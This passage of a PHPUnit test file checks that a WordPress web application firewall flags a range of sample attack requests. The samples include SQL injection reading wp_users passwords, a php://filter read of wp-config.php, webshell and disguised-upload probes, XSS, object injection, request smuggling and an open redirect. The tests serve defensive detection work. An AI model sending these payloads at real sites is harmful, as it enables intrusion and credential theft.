        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-003', $result['rules']);
    }

    public function testRemoteFileInclusionProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/index.php',
            'query_string' => 'template=php://filter/convert.base64-encode/resource=wp-config.php',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-010', $result['rules']);
    }

    public function testUploadExtensionEvasionProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-admin/async-upload.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'filename=shell.php.jpg',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-011', $result['rules']);
    }

    public function testMultipartUploadFilenameMetadataMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-admin/async-upload.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'multipart/form-data; boundary=test',
            'files' => [
                'file' => [
                    'name' => 'shell.php.jpg',
                    'type' => 'image/jpeg',
                    'size' => 12,
                ],
            ],
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-011', $result['rules']);
        self::assertContains('body', array_column($result['rule_details'], 'field'));
    }

    public function testMultipartUploadMetadataFromGlobalsMatches(): void
    {
        $server = $_SERVER;
        try {
            $_SERVER = [
                'REQUEST_URI' => '/wp-admin/async-upload.php',
                'QUERY_STRING' => '',
                'HTTP_USER_AGENT' => 'Mozilla',
                'REQUEST_METHOD' => 'POST',
                'CONTENT_TYPE' => 'multipart/form-data; boundary=test',
                'REMOTE_ADDR' => '192.0.2.10',
            ];
            $_FILES = [
                'file' => [
                    'name' => 'shell.php.jpg',
                    'type' => 'image/jpeg',
                    'tmp_name' => '/tmp/php123',
                    'error' => 0,
                    'size' => 12,
                ],
            ];

            $request = MinimalWaf::requestFromGlobals(new WafSettings());
            $result = (new MinimalWaf())->evaluate($request);
        } finally {
            $_SERVER = $server;
            $_FILES = [];
        }

        self::assertContains('upload_metadata', $request['body_sources']);
        self::assertStringContainsString('filename="shell.php.jpg"', $request['body']);
        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-011', $result['rules']);
        self::assertContains('body', array_column($result['rule_details'], 'field'));
    }

    public function testMultipartUploadRawPartHeadersMatchWithoutReadingBinaryPayload(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-admin/async-upload.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'multipart/form-data; boundary=test',
            'body' => "--test\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nBINARY",
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-011', $result['rules']);
    }

    public function testWebshellControlProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-content/uploads/c99.php',
            'query_string' => 'cmd=whoami',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-012', $result['rules']);
    }

    public function testVerifiedJetpackOnlySuppressesTheXmlRpcPathSignal(): void
    {
        $waf = new MinimalWaf();
        $post = [
            'uri' => '/xmlrpc.php?for=jetpack',
            'path' => '/xmlrpc.php',
            'query_string' => 'for=jetpack',
            'method' => 'POST',
            'user_agent' => 'Jetpack by WordPress.com',
            'content_type' => 'text/xml',
        ];
        self::assertContains('SX-WAF-WP-003', $waf->evaluate($post)['rules']);
        $post['verified_jetpack_xmlrpc'] = true;
        self::assertNotContains('SX-WAF-WP-003', $waf->evaluate($post)['rules']);
        self::assertContains('SX-WAF-WP-003', $waf->evaluate(['query_string' => 'for=jetpack&author=1'] + $post)['rules']);
        self::assertContains('SX-WAF-WP-004', $waf->evaluate([
            'body' => '<methodCall><methodName>system.multicall</methodName></methodCall>',
        ] + $post)['rules']);
    }

    public function testXmlRpcAmplificationProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/xmlrpc.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'text/xml',
            'body' => '<methodCall><methodName>system.multicall</methodName></methodCall>',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-004', $result['rules']);
    }

    public function testWordPressAuthAbuseSignalIsLogOnlyByDefault(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-login.php',
            'query_string' => '',
            'user_agent' => 'Hydra',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'log=admin&pwd=password',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-005', $result['rules']);
        self::assertSame('log', $result['action']);
        self::assertFalse($result['would_block']);
    }

    public function testAggregateScoreDoesNotBlockByDefault(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-ONE',
                'name' => 'One',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~alpha~'],
                'score' => 15,
                'action' => 'log',
            ],
            [
                'id' => 'SX-WAF-TEST-TWO',
                'name' => 'Two',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~beta~'],
                'score' => 15,
                'action' => 'log',
            ],
        ], new WafSettings([
            'mode' => 'enforce',
        ]));

        $result = $waf->evaluate([
            'uri' => '/',
            'query_string' => 'alpha=1&beta=1',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame(30, $result['score']);
        self::assertSame('log', $result['action']);
        self::assertSame('none', $result['score_threshold_action']);
    }

    public function testAggregateScoreThresholdCanBlockWhenExplicitlyEnabled(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-ONE',
                'name' => 'One',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~alpha~'],
                'score' => 15,
                'action' => 'log',
            ],
            [
                'id' => 'SX-WAF-TEST-TWO',
                'name' => 'Two',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~beta~'],
                'score' => 15,
                'action' => 'log',
            ],
        ], new WafSettings([
            'mode' => 'enforce',
            'anomaly_threshold_enabled' => true,
            'anomaly_challenge_threshold' => 10,
            'anomaly_block_threshold' => 20,
        ]));

        $result = $waf->evaluate([
            'uri' => '/',
            'query_string' => 'alpha=1&beta=1',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('block', $result['action']);
        self::assertSame('block', $result['score_threshold_action']);
        self::assertContains('SHIELDX-WAF-SCORE-THRESHOLD', $result['blocking_rules']);
    }

    public function testPluginEndpointProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-content/plugins/example/backup.zip',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-006', $result['rules']);
    }

    public function testApplicationSignalUploadsPhpExecutionProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-content/uploads/2026/06/shell.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-CS-001', $result['rules']);
    }

    public function testApplicationSignalUploadsDirectoryListingProbeIsLogOnlyByDefault(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-content/uploads/2026/06/?C=N;O=D',
            'query_string' => 'C=N;O=D',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-CS-002', $result['rules']);
        self::assertSame('log', $result['action']);
        self::assertFalse($result['would_block']);
    }

    public function testApplicationSignalNormalMediaFileDoesNotMatchUploadsRules(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-content/uploads/2026/06/photo.jpg',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertFalse($result['matched']);
        self::assertNotContains('SX-WAF-WP-CS-001', $result['rules']);
        self::assertNotContains('SX-WAF-WP-CS-002', $result['rules']);
    }

    public function testApplicationSignalVirtualPatchActionProbeIsLogOnlyByDefault(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-admin/admin-ajax.php?action=revslider_ajax_action',
            'query_string' => 'action=revslider_ajax_action',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'action=revslider_ajax_action&client_action=get_captions_css',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-CS-003', $result['rules']);
        self::assertSame('log', $result['action']);
        self::assertFalse($result['would_block']);
    }

    /** The server runs admin-ajax.php and wp-login.php also when the address has more text behind the file name. */
    public function testScriptPatternsAlsoMatchAnAddressWithTextBehindTheFile(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings(['mode' => 'enforce']));
        foreach ([
            'admin-ajax.php?action=my_backup' => 'SX-WAF-WP-006', 'admin-ajax.php/x?action=my_backup' => 'SX-WAF-WP-006',
            'admin-ajax.php/x/y.css?a=1&action=site_export' => 'SX-WAF-WP-006', '/admin-ajax.php/?action=my_import' => 'SX-WAF-WP-006',
            '../wp-login.php/x?reauth=1&reauth=1&' => 'SX-WAF-WP-005', 'admin-ajax.php/x?action=heartbeat' => '', 'post.php/admin-ajax?action=my_backup' => '',
        ] as $uri => $rule) {
            $result = $waf->evaluate(['uri' => '/wp-admin/' . $uri, 'query_string' => explode('?', $uri)[1], 'user_agent' => 'Mozilla/5.0', 'method' => 'GET']);
            self::assertSame($rule !== '', array_intersect(['SX-WAF-WP-005', 'SX-WAF-WP-006'], $result['rules']) !== [], $uri);
            if ($rule !== '') {
                self::assertContains($rule, $result['rules'], $uri);
            }
        }
    }

    public function testApplicationSignalNormalWordPressAdminRestAndAjaxDoNotMatch(): void
    {
        $waf = new MinimalWaf();

        $admin = $waf->evaluate([
            'uri' => '/wp-admin/admin.php?page=shield-x-waf',
            'query_string' => 'page=shield-x-waf',
            'user_agent' => 'Mozilla/5.0 Chrome/149.0.0.0 Safari/537.36',
            'method' => 'GET',
        ]);
        $rest = $waf->evaluate([
            'uri' => '/wp-json/wp/v2/posts?context=edit',
            'query_string' => 'context=edit',
            'user_agent' => 'Mozilla/5.0 Chrome/149.0.0.0 Safari/537.36',
            'method' => 'GET',
        ]);
        $ajax = $waf->evaluate([
            'uri' => '/wp-admin/admin-ajax.php?action=heartbeat',
            'query_string' => 'action=heartbeat',
            'user_agent' => 'Mozilla/5.0 Chrome/149.0.0.0 Safari/537.36',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'action=heartbeat&data=%7B%7D',
        ]);

        self::assertFalse($admin['matched']);
        self::assertFalse($rest['matched']);
        self::assertFalse($ajax['matched']);
    }

    public function testApplicationSignalMissingUserAgentProbeIsLogOnlyByDefault(): void
    {
        $waf = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
        ]));

        $result = $waf->evaluate([
            'uri' => '/wp-login.php',
            'query_string' => '',
            'user_agent' => '',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-WP-CS-004', $result['rules']);
        self::assertSame('log', $result['action']);
    }

    public function testApplicationSignalRuleDisableAndActionOverrideStillWork(): void
    {
        $disabled = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'disabled_rules' => ['SX-WAF-WP-CS-001'],
        ]));
        $blocked = new MinimalWaf(MinimalWaf::defaultRules(), new WafSettings([
            'mode' => 'enforce',
            'rule_actions' => [
                'SX-WAF-WP-CS-002' => 'block',
            ],
        ]));

        $disabledResult = $disabled->evaluate([
            'uri' => '/wp-content/uploads/shell.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);
        $blockedResult = $blocked->evaluate([
            'uri' => '/wp-content/uploads/?C=N;O=D',
            'query_string' => 'C=N;O=D',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertNotContains('SX-WAF-WP-CS-001', $disabledResult['rules']);
        self::assertContains('SX-WAF-WP-CS-002', $blockedResult['rules']);
        self::assertSame('block', $blockedResult['action']);
    }

    public function testOpenRedirectProbeMatchesWithoutFlaggingLocalWordPressRedirect(): void
    {
        $waf = new MinimalWaf();
        $malicious = $waf->evaluate([
            'uri' => '/wp-login.php',
            'query_string' => 'redirect_to=https%3A%2F%2Fevil.test%2Fcollect',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);
        $local = $waf->evaluate([
            'uri' => '/wp-login.php',
            'query_string' => 'redirect_to=https%3A%2F%2Fexample.test%2Fwp-admin%2F%3Fsecretpath',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($malicious['matched']);
        self::assertContains('SX-WAF-CRS-013', $malicious['rules']);
        self::assertNotContains('SX-WAF-CRS-013', $local['rules']);
    }

    public function testPhpObjectInjectionProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-json/plugin/v1/load',
            'query_string' => 'payload=O:8:"Exploit":1:{s:1:"x";s:1:"y";}',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-014', $result['rules']);
    }

    public function testNoSqlInjectionProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-json/custom/v1/search',
            'query_string' => 'filter[$ne]=admin',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-015', $result['rules']);
    }

    public function testRequestSmugglingHeaderProbeMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'headers' => [
                'transfer-encoding' => 'chunked',
                'content-length' => '4',
            ],
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-016', $result['rules']);
    }

    public function testDisabledRuleDoesNotMatch(): void
    {
        $rule = MinimalWaf::defaultRules()[0];
        $rule['enabled'] = false;

        $result = (new MinimalWaf([$rule]))->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertFalse($result['matched']);
        self::assertSame([], $result['rules']);
    }

    public function testRuleSummaryIncludesCategoriesAndSeverities(): void
    {
        $summary = (new MinimalWaf())->ruleSummary();

        self::assertSame(count(MinimalWaf::defaultRules()), $summary['total']);
        self::assertSame(count(MinimalWaf::defaultRules()), $summary['enabled']);
        self::assertArrayHasKey('SQLi', $summary['categories']);
        self::assertArrayHasKey('critical', $summary['severities']);
    }

    public function testRuleMetadataUsesShieldXOwnedFamilyLabels(): void
    {
        $appSecIds = [
            'SX-WAF-WP-CS-001',
            'SX-WAF-WP-CS-002',
            'SX-WAF-WP-CS-003',
            'SX-WAF-WP-CS-004',
        ];
        $appSecRules = [];

        foreach (MinimalWaf::defaultRules() as $rule) {
            self::assertArrayNotHasKey('upstream', $rule);
            self::assertArrayNotHasKey('source_url', $rule);
            self::assertArrayHasKey('rule_family', $rule);
            self::assertIsString($rule['rule_family']);

            if (in_array((string) ($rule['id'] ?? ''), $appSecIds, true)) {
                $appSecRules[(string) $rule['id']] = $rule;
            }
        }

        self::assertSame($appSecIds, array_keys($appSecRules));
        foreach ($appSecRules as $rule) {
            self::assertSame('SHIELD-X managed, AppSec ruleset', $rule['source']);
            self::assertSame('SHIELD-X managed, AppSec ruleset', $rule['rule_family']);
        }
    }

    public function testBrowserAndIpHelpers(): void
    {
        self::assertSame('Chrome', MinimalWaf::browserFromUserAgent('Mozilla/5.0 Chrome/126.0 Safari/537.36'));
        self::assertSame('WPScan', MinimalWaf::browserFromUserAgent('WPScan v3.8.25'));
        self::assertSame('Other', MinimalWaf::browserFromUserAgent('WPScannerLite'));
        self::assertSame('10.0.0.1', MinimalWaf::clientIpFromServer([
            'HTTP_X_FORWARDED_FOR' => '203.0.113.10, 10.0.0.2',
            'REMOTE_ADDR' => '10.0.0.1',
        ]));
    }

    public function testTrustedProxyCanEnableSelectedForwardedHeader(): void
    {
        $settings = new WafSettings([
            'trusted_proxy_header' => 'x_forwarded_for',
            'trusted_proxy_cidrs' => ['10.0.0.0/24'],
        ]);

        self::assertSame('203.0.113.10', MinimalWaf::clientIpFromServer([
            'HTTP_X_FORWARDED_FOR' => '203.0.113.10, 10.0.0.2',
            'REMOTE_ADDR' => '10.0.0.1',
        ], $settings));
    }

    public function testRequestFromGlobalsReportsTrustedProxyState(): void
    {
        $settings = new WafSettings([
            'trusted_proxy_header' => 'x_forwarded_for',
            'trusted_proxy_cidrs' => ['10.0.0.0/24'],
        ]);
        $server = $_SERVER;

        try {
            $_SERVER = [
                'REQUEST_URI' => '/',
                'QUERY_STRING' => '',
                'HTTP_USER_AGENT' => 'Mozilla',
                'REQUEST_METHOD' => 'GET',
                'REMOTE_ADDR' => '10.0.0.1',
                'HTTP_X_FORWARDED_FOR' => '203.0.113.10, 10.0.0.1',
            ];

            $request = MinimalWaf::requestFromGlobals($settings);
        } finally {
            $_SERVER = $server;
        }

        self::assertTrue($request['trusted_proxy']);
        self::assertSame('203.0.113.10', $request['ip']);
    }

    public function testRequestFromGlobalsIncludesServerIps(): void
    {
        $server = $_SERVER;

        try {
            $_SERVER = [
                'REQUEST_URI' => '/',
                'QUERY_STRING' => '',
                'HTTP_USER_AGENT' => 'Mozilla',
                'REQUEST_METHOD' => 'GET',
                'REMOTE_ADDR' => '198.51.100.25',
                'SERVER_ADDR' => '192.0.2.10',
                'LOCAL_ADDR' => '192.0.2.11',
            ];

            $request = MinimalWaf::requestFromGlobals(new WafSettings());
        } finally {
            $_SERVER = $server;
        }

        self::assertContains('192.0.2.10', $request['server_ips']);
        self::assertContains('192.0.2.11', $request['server_ips']);
    }

    public function testRequestFromGlobalsSkipsServerIpExpansionWhenProxyHeadersArePresent(): void
    {
        $settings = new WafSettings([
            'ip_blocklist' => ['198.51.100.25'],
        ]);
        $server = $_SERVER;

        try {
            $_SERVER = [
                'REQUEST_URI' => '/',
                'QUERY_STRING' => '',
                'HTTP_USER_AGENT' => 'Mozilla',
                'REQUEST_METHOD' => 'GET',
                'REMOTE_ADDR' => '198.51.100.25',
                'SERVER_ADDR' => '192.0.2.10',
                'LOCAL_ADDR' => '192.0.2.11',
                'HTTP_X_FORWARDED_FOR' => '203.0.113.10',
            ];

            $request = MinimalWaf::requestFromGlobals($settings);
        } finally {
            $_SERVER = $server;
        }

        self::assertSame(['192.0.2.10', '192.0.2.11'], $request['server_ips']);
        self::assertSame('block', $settings->assessRequest($request)['action']);
        self::assertSame('ip_blocklist', $settings->assessRequest($request)['reason']);
    }

    public function testLongBodyUsesConfiguredCapAndReportsTruncation(): void
    {
        $waf = new MinimalWaf(null, new WafSettings([
            'max_body_inspection_bytes' => 8192,
        ]));

        $result = $waf->evaluate([
            'uri' => '/contact',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => str_repeat('A', 9000),
        ]);

        self::assertTrue($result['body_truncated']);
        self::assertContains('body', $result['inspected_surfaces']);
    }

    public function testUnverifiedBackupEnvelopeStillChecksTruncation(): void
    {
        $request = [
            'path' => '/', 'method' => 'POST',
            'query_string' => 'rest_route=/jetpack/v4/backup-helper-script&_for=jetpack&token=test&timestamp=1&nonce=test&body-hash=test&signature=test',
            'body' => str_repeat('x', 40000),
        ];
        $result = (new MinimalWaf(null, new WafSettings(['mode' => 'enforce'])))->evaluate($request);
        self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $result['blocking_rules']);
        $request['body'] = 'SQL tutorial: UNION SELECT explained';
        $rejected = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']), static function (): bool {
            return false;
        });
        self::assertContains('SX-WAF-CRS-001', $rejected->evaluate($request)['blocking_rules']);
    }

    public function testJetpackBackupHelperVersionsDoNotTreatSqlDumpBodyAsAnAttack(): void
    {
        foreach (['v4', 'v5', 'v10', 'v123754', 'v4.1'] as $version) {
            $result = (new MinimalWaf(null, new WafSettings([
                'mode' => 'enforce',
                'max_body_inspection_bytes' => 8192,
            ]), static function (): bool { return true; }))->evaluate([
                'uri' => '/',
                'path' => '/',
                'query_string' => 'rest_route=' . rawurlencode('/jetpack/' . $version . '/backup-helper-script')
                    . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
                    . '&body-hash=hash-value&signature=signature-value',
                'user_agent' => 'Jetpack',
                'method' => 'POST',
                'content_type' => 'application/x-www-form-urlencoded',
                'body' => 'SELECT password FROM wp_users ' . str_repeat('x', 9000),
            ]);

            self::assertTrue($result['body_truncated'], $version);
            self::assertFalse($result['matched'], $version);
            self::assertSame('log', $result['action'], $version);
            self::assertNotContains('SX-WAF-CRS-001', $result['rules'], $version);
            self::assertNotContains('SHIELDX-WAF-BODY-TRUNCATED', $result['rules'], $version);
        }
    }

    public function testJetpackBackupHelperExceptionRejectsMalformedOrUnrelatedRoutes(): void
    {
        $requests = [
            [
                'query_string' => 'rest_route=' . rawurlencode('/jetpack/v5/backup-helper-script')
                    . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
                    . '&body-hash=hash-value',
            ],
            [
                'query_string' => 'rest_route=' . rawurlencode('/jetpack/v5-beta/backup-helper-script')
                    . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
                    . '&body-hash=hash-value&signature=signature-value',
            ],
            [
                'query_string' => 'rest_route=' . rawurlencode('/other/v5/backup-helper-script')
                    . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
                    . '&body-hash=hash-value&signature=signature-value',
            ],
        ];

        foreach ($requests as $request) {
            $result = (new MinimalWaf(null, new WafSettings([
                'mode' => 'enforce',
                'max_body_inspection_bytes' => 8192,
            ]), static function (): bool { return true; }))->evaluate(array_merge([
                'uri' => '/',
                'path' => '/',
                'user_agent' => 'Jetpack',
                'method' => 'POST',
                'content_type' => 'application/x-www-form-urlencoded',
                'body' => 'SELECT password FROM wp_users ' . str_repeat('x', 9000),
            ], $request));

            self::assertTrue($result['matched']);
            self::assertContains('SX-WAF-CRS-001', $result['rules']);
            self::assertContains('SHIELDX-WAF-BODY-TRUNCATED', $result['rules']);
            self::assertSame('block', $result['action']);
        }
    }

    public function testJetpackBackupHelperStillInspectsQueryAndNonSqlBodyRules(): void
    {
        $query = 'rest_route=' . rawurlencode('/jetpack/v5/backup-helper-script')
            . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
            . '&body-hash=hash-value&signature=signature-value'
            . '&probe=1%20UNION%20SELECT%20password%20FROM%20wp_users';

        $queryResult = (new MinimalWaf(null, new WafSettings(['mode' => 'enforce']), static function (): bool { return true; }))->evaluate([
            'uri' => '/',
            'path' => '/',
            'query_string' => $query,
            'user_agent' => 'Jetpack',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'safe backup payload',
        ]);

        self::assertContains('SX-WAF-CRS-001', $queryResult['rules']);
        self::assertSame('block', $queryResult['action']);

        $bodyResult = (new MinimalWaf(null, new WafSettings(['mode' => 'enforce']), static function (): bool { return true; }))->evaluate([
            'uri' => '/',
            'path' => '/',
            'query_string' => 'rest_route=' . rawurlencode('/jetpack/v5/backup-helper-script')
                . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
                . '&body-hash=hash-value&signature=signature-value',
            'user_agent' => 'Jetpack',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => '<script>alert(1)</script>' . str_repeat('x', 9000),
        ]);

        self::assertContains('SX-WAF-CRS-003', $bodyResult['rules']);
        self::assertSame('block', $bodyResult['action']);
    }

    public function testJetpackBackupHelperUsesUriQueryWhenServerQueryStringIsEmpty(): void
    {
        $uri = '/?rest_route=' . rawurlencode('/jetpack/v123754/backup-helper-script')
            . '&_for=jetpack&token=token-key&timestamp=1789279527&nonce=nonce-value'
            . '&body-hash=hash-value&signature=signature-value';

        $result = (new MinimalWaf(null, new WafSettings([
            'mode' => 'enforce',
            'max_body_inspection_bytes' => 8192,
        ]), static function (): bool { return true; }))->evaluate([
            'uri' => $uri,
            'path' => '/',
            'query_string' => '',
            'user_agent' => 'Jetpack',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => 'SELECT password FROM wp_users ' . str_repeat('x', 9000),
        ]);

        self::assertTrue($result['body_truncated']);
        self::assertFalse($result['matched']);
        self::assertSame('log', $result['action']);
        self::assertNotContains('SX-WAF-CRS-001', $result['rules']);
        self::assertNotContains('SHIELDX-WAF-BODY-TRUNCATED', $result['rules']);
    }

    public function testUnicodeEscapedXssPayloadMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/contact',
            'query_string' => 'message=\\u003cscript\\u003ealert(1)\\u003c/script\\u003e',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-003', $result['rules']);
    }

    public function testBoundedBase64PayloadExpansionMatches(): void
    {
        $payload = base64_encode('<script>alert(1)</script>');
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/contact',
            'query_string' => 'message=' . $payload,
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-003', $result['rules']);
    }

    public function testRegexEvaluationCompletesForLongEvasionPayload(): void
    {
        $payload = str_repeat('%252e%252e%252f<script>alert(1)</script> UNION SELECT ', 400);
        $started = microtime(true);

        $result = (new MinimalWaf())->evaluate([
            'uri' => '/?q=' . $payload,
            'query_string' => 'q=' . $payload,
            'user_agent' => str_repeat('Mozilla ', 200),
            'method' => 'GET',
        ]);

        self::assertIsBool($result['matched']);
        self::assertLessThan(1.0, microtime(true) - $started);
    }

    public function testVirtualPatchMatcherRequiresBothMethodAndPathEnvelope(): void
    {
        $waf = new MinimalWaf([[
            'id' => 'SX-VP-TEST.001',
            'name' => 'Virtual patch fixture',
            'category' => 'virtual_patch',
            'severity' => 'high',
            'score' => 100,
            'fields' => ['body'],
            'patterns' => ['~dangerous_payload~i'],
            'methods' => ['POST'],
            'path_prefixes' => ['/wp-json/example/v1/'],
            'action' => 'block',
        ]], new WafSettings(['mode' => 'enforce']));

        $wrongMethod = $waf->evaluate(['uri' => '/wp-json/example/v1/save', 'path' => '/wp-json/example/v1/save', 'method' => 'GET', 'body' => 'dangerous_payload']);
        $wrongPath = $waf->evaluate(['uri' => '/safe', 'path' => '/safe', 'method' => 'POST', 'body' => 'dangerous_payload']);
        $matched = $waf->evaluate(['uri' => '/wp-json/example/v1/save', 'path' => '/wp-json/example/v1/save', 'method' => 'POST', 'body' => 'dangerous_payload']);

        self::assertFalse($wrongMethod['matched']);
        self::assertFalse($wrongPath['matched']);
        self::assertTrue($matched['matched']);
        self::assertSame('block', $matched['action']);
    }

    public function testVirtualPatchFormMatcherSupportsRawAndNormalizedFieldSeparators(): void
    {
        $waf = new MinimalWaf([[
            'id' => 'SX-VP-FORM.001',
            'name' => 'Virtual patch form fixture',
            'category' => 'virtual_patch',
            'severity' => 'medium',
            'score' => 0,
            'fields' => ['body'],
            'patterns' => ['~(?:^|[&\r\n])action=pm_delete_notification(?:[&\r\n]|$)~i'],
            'methods' => ['POST'],
            'path_prefixes' => ['/wp-admin/admin-ajax.php'],
            'action' => 'log',
        ]]);

        $raw = $waf->evaluate([
            'uri' => '/wp-admin/admin-ajax.php',
            'path' => '/wp-admin/admin-ajax.php',
            'method' => 'POST',
            'body' => 'action=pm_delete_notification&id=9471',
        ]);
        $normalized = $waf->evaluate([
            'uri' => '/wp-admin/admin-ajax.php',
            'path' => '/wp-admin/admin-ajax.php',
            'method' => 'POST',
            'body' => "action=pm_delete_notification\nid=9471",
        ]);
        $benign = $waf->evaluate([
            'uri' => '/wp-admin/admin-ajax.php',
            'path' => '/wp-admin/admin-ajax.php',
            'method' => 'POST',
            'body' => "action=pm_load_more_notification\nid=9471",
        ]);

        self::assertTrue($raw['matched']);
        self::assertTrue($normalized['matched']);
        self::assertFalse($benign['matched']);
    }

    /** Issue 1322: field names such as "onsale" are not event handlers. */
    public function testIssue1322PlainFieldNamesStartingWithOnAreAllowed(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $form = ['method' => 'POST', 'content_type' => 'application/x-www-form-urlencoded'];
        foreach ([
            ['query_string' => 'onsale=1'],
            ['query_string' => 'onboarding=1'],
            ['query_string' => 'onlinestore=1'],
            ['query_string' => 'color=red&ongoing=true'],
            ['query_string' => 'onsale=1&color=dark%20red'],
